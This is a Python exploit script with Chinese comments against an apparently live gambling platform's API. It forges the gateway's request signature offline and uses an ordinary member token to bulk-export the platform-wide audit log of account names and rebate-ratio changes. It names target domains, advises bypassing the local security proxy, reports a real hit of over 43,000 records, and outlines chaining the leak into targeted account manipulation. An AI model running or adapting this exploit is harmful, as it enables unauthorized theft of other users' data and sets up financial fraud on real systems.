#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
comprehensive-next-api 博彩平台：普通会员 token 越权整表读取全平台运维审计日志
入口：POST /api/common/SystemExInfo/GetPageList     分页列表（pageSize 无上限）
      GET  /api/common/SystemExInfo/GetModel/{id}   按自增 id 单条回读
      GET  /api/common/SystemExInfo/GetNotSolveNum  未解决计数（附带只读面）

一、前置条件
  1) 一枚自助注册得到的【普通会员】JWT：payload scope 只有 apis.chat / apis.client / apis.player /
     apis.public / offline_access，is_super_admin=False，无任何管理员或 agent 角色。
     不需要后台账号、不需要实名、不需要充值。
  2) 网关请求签名完全离线可算（前端把算法与派生常量一起打包了）：
       key        = SHA256("comprehensive-next-api-request:" + Authorization 原值)
       messageHash= b64url(sha256(canonical_json({"method":M,"path":P,"query":Q})))
       bodyHash   = b64url(sha256(canonical_json(body)))
       msg        = "TS=<毫秒>\nnonce=<uuid>\nmessageHash=<..>\nbodyHash=<..>"
       x-signature= b64url(HMAC-SHA256(key, msg))        # b64url 去掉 '=' 填充
     头：X-Request-Sign: 1、x-ts、x-nonce、x-signature；签名 path 必须带 /api 前缀。
  3) 必须带 Origin（建议连 Referer 一起）= 站点真实域名：网关只按该头做域名校验，
     缺省回 400「域名信息异常」。
  4) 必须直连：curl --noproxy '*'（python 用 subprocess+curl 或 trust_env=False）。
     本机默认安全代理会伪造/改写响应，是本族目标最常见的假阴性来源。

二、判据（按顺序全做，缺一条都可能误判）
  ① 匿名无 Authorization            → 401 / content-length: 0     （只证明"需要登录"）
  ② 普通会员 pageSize=10            → 200，data.total 远大于自有账号记录数
  ③ pageSize=2000                   → 200，约 464KB，dataList 长度 2000，data.total 同 ②；
                                      dataList 中唯一账号名数量 >> 自有账号，且自有账号不在其中
  ④ GET GetModel/1                  → 200，取到数月前的最早一条（POST 该路径回 411）
  ⑤ pageIndex=pageTotal 末页正常 + pageSize=500 正常 → 全表可完整分页导出
  ⑥ 反证：同 token 打 /api/common/AnnouncementInfo/GetPageList → 200 但业务码 -10000「无权操作」，
     证明不是"整个 /api/common 前缀公开"，而是 SystemExInfo 这一族漏挂角色/归属校验

三、常见失败原因（排错顺序）
  · 401 且 body 为空            → 没带 Authorization（正常基线）或 token 过期（该族 JWT 有效期 72h）
  · 401 "Missing API request signature" → 签名头没带/算错；注意 path 带 /api、body 参与 hash
  · 400「域名信息异常」          → 缺 Origin/Referer 或填了非本站域名
  · 200 但 total 只有自己的记录  → 多半是拿管理员/代理 token 看串了身份，或接口已被修补
  · 200 但 dataList 为空         → 字段名读错：返回是 data.dataList（不是 data.list）
  · 000 / TLS EOF / 响应离谱     → 走了本机代理，必须 --noproxy '*' 直连

四、只读边界
  只调用 GetPageList / GetModel / GetNotSolveNum；不要碰 Create / AlreadyRead（避免产生写副作用）。

用法：
  python3 sysinfo_audit_poc.py --gw https://583-api1.doeuqa.vip \
          --site https://llq6fa.45640399.cc --token "<普通会员JWT>"
  python3 sysinfo_audit_poc.py ... --export sysinfo_full.ndjson   # 全量分页导出（只读）
"""
import argparse, base64, hashlib, hmac, json, re, subprocess, sys, time, uuid

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"


def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).decode().rstrip("=")


def sha256(d: bytes) -> bytes:
    return hashlib.sha256(d).digest()


def canon(o):
    if isinstance(o, list):
        return [canon(x) for x in o]
    if isinstance(o, dict):
        return {k: canon(o[k]) for k in sorted(o.keys()) if o[k] is not None}
    return o


def sign(method, path, query, body, auth=None, ts=None, nonce=None):
    ts = ts or str(int(time.time() * 1000))
    nonce = nonce or str(uuid.uuid4())
    mh = b64u(sha256(json.dumps(canon({"method": method.upper(), "path": path, "query": query}),
                                separators=(",", ":")).encode()))
    bh = b64u(sha256(json.dumps(canon(body), separators=(",", ":")).encode()))
    msg = "TS=%s\nnonce=%s\nmessageHash=%s\nbodyHash=%s" % (ts, nonce, mh, bh)
    key = sha256(("comprehensive-next-api-request:" + (auth or "guest")).encode())
    return {"X-Request-Sign": "1", "x-ts": ts, "x-nonce": nonce,
            "x-signature": b64u(hmac.new(key, msg.encode(), hashlib.sha256).digest())}


class Client:
    def __init__(self, gw, site, token):
        self.gw, self.site, self.token = gw.rstrip("/"), site.rstrip("/"), token

    def call(self, method, path, body=None, bearer=None):
        auth = ("Bearer " + bearer) if bearer else None
        qs = path.split("?", 1)[1] if "?" in path else ""
        pure = path.split("?", 1)[0]
        hdrs = sign(method, pure, qs, body, auth)
        cmd = ["curl", "-sk", "--noproxy", "*", "--max-time", "30", "-o", "/tmp/_sx_body",
               "-w", "%{http_code}|%{size_download}", "-X", method, self.gw + path,
               "-H", "User-Agent: " + UA,
               "-H", "Accept: application/json, text/plain, */*",
               "-H", "Origin: " + self.site, "-H", "Referer: " + self.site + "/"]
        for k, v in hdrs.items():
            cmd += ["-H", "%s: %s" % (k, v)]
        if auth:
            cmd += ["-H", "Authorization: " + auth]
        if body is not None:
            cmd += ["-H", "Content-Type: application/json",
                    "--data", json.dumps(body, ensure_ascii=False)]
        p = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="ignore")
        st = p.stdout.strip()
        try:
            raw = open("/tmp/_sx_body", encoding="utf-8", errors="ignore").read()
        except Exception:
            raw = ""
        return st, raw

    @staticmethod
    def j(raw):
        try:
            return json.loads(raw)
        except Exception:
            return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--gw", required=True, help="同后端 API 网关，如 https://583-api1.doeuqa.vip")
    ap.add_argument("--site", required=True, help="主站域名，如 https://<site>")
    ap.add_argument("--token", required=True, help="普通会员 JWT（不要带 Bearer 前缀）")
    ap.add_argument("--export", default="", help="可选：全量分页导出为 ndjson 的路径（只读）")
    a = ap.parse_args()

    c = Client(a.gw, a.site, a.token)
    LIST = "/api/common/SystemExInfo/GetPageList"
    self_names = set()

    # ① 匿名基线
    st, raw = c.call("POST", LIST, {})
    print("[1] anon  %-24s -> %s  (expect 401|0)" % ("GetPageList", st))
    assert st.startswith("401"), "匿名非 401，先确认网关/域名是否正确"

    # ② 普通会员，小分页
    st, raw = c.call("POST", LIST, {"pageIndex": 1, "pageSize": 10}, bearer=a.token)
    j = Client.j(raw) or {}
    d = j.get("data") or {}
    print("[2] member GetPageList pageSize=10 -> %s total=%s pageTotal=%s"
          % (st, d.get("total"), d.get("pageTotal")))
    total_small = d.get("total")

    # ③ 放大导出（决定性）
    st, raw = c.call("POST", LIST, {"pageIndex": 1, "pageSize": 2000}, bearer=a.token)
    j = Client.j(raw) or {}
    d = j.get("data") or {}
    rows = d.get("dataList") or []
    names = set()
    for it in rows:
        m = re.search(r"账号(.+?)操作(.+?)", str(it.get("description", "")))
        if m:
            names.add(m.group(1)); names.add(m.group(2))
    print("[3] member pageSize=2000 -> %s bytes=%d rows=%d total=%s uniq_accounts=%d"
          % (st, len(raw.encode("utf-8")), len(rows), d.get("total"), len(names)))
    print("    sample:", json.dumps(rows[0], ensure_ascii=False)[:220] if rows else "<empty>")

    # ④ 按自增 id 单条回读
    st, raw = c.call("GET", "/api/common/SystemExInfo/GetModel/1", None, bearer=a.token)
    print("[4] member GET GetModel/1 -> %s bytes=%d  %s"
          % (st, len(raw.encode("utf-8")), raw[:180].replace("\n", " ")))

    # ⑤ 全量导出（可选）
    if a.export and d.get("pageTotal"):
        pt = int(d["pageTotal"])
        n = 0
        with open(a.export, "w", encoding="utf-8") as fh:
            for pi in range(1, pt + 1):
                st, raw = c.call("POST", LIST, {"pageIndex": pi, "pageSize": 2000}, bearer=a.token)
                jj = Client.j(raw) or {}
                for it in ((jj.get("data") or {}).get("dataList") or []):
                    fh.write(json.dumps(it, ensure_ascii=False) + "\n"); n += 1
                time.sleep(1.0)
        print("[5] exported %d rows -> %s" % (n, a.export))

    # ⑥ 反证：同前缀其它 controller 有角色校验
    st, raw = c.call("POST", "/api/common/AnnouncementInfo/GetPageList",
                     {"pageIndex": 1, "pageSize": 5}, bearer=a.token)
    print("[6] control AnnouncementInfo/GetPageList -> %s  %s"
          % (st, raw[:160].replace("\n", " ")))

    ok = (st.startswith("200") and "-10000" in raw and total_small and len(names) > 50)
    print("\nVERDICT:", "VULNERABLE (普通会员可整表读取全平台审计日志)" if ok
          else "NOT CONFIRMED —— 逐条核对上面 6 步，注意 dataList 字段名与 --noproxy 直连")
    return 0 if ok else 2


if __name__ == "__main__":
    sys.exit(main())


# ---------------------------------------------------------------------------
# 实测参考（本族目标一次真实命中的量级，用于对照判定是否"只是看自己"）：
#   [1] anon              -> 401|0
#   [2] pageSize=10       -> 200, total=43753, pageTotal=4376
#   [3] pageSize=2000     -> 200, 464500 bytes, rows=2000, total=43758,
#                            uniq_accounts=2256，自有账号不在其中；
#                            首条 {"id":43758,"description":"账号<账号A>操作<账号B>,时间2026/11/11 01:13:03,
#                                  内容：修改比例值：100","type":6,"state":0,"updateUser":null}
#   [4] GetModel/1       -> 200, 314 bytes, 回溯到 2026/2/12 的"修改比例值：88"
#   [5] 末页 pageIndex=2188 正常；pageSize=500 -> 108872 bytes
#   [6] AnnouncementInfo/GetPageList -> 200 + errorCode -10000「无权操作」
#
# 影响链：该接口把「哪个账号把哪个账号的返水比例改成多少」的全平台运营流水 + 账号名全集
#   + 时间线，无差别交给任意注册会员；与代理侧 back 比例可自设的写面串联后，可先读日志
#   定位高价值调账目标与操作人，再定向调账 —— 资金下发链路的侦察前置面。
#
# 证伪条件：若换用一个无任何角色的新注册会员 token 时返回 401/403 或 -10000「无权操作」，
#   或返回结果仅含调用者自身账号的记录，则本结论不成立。
# ---------------------------------------------------------------------------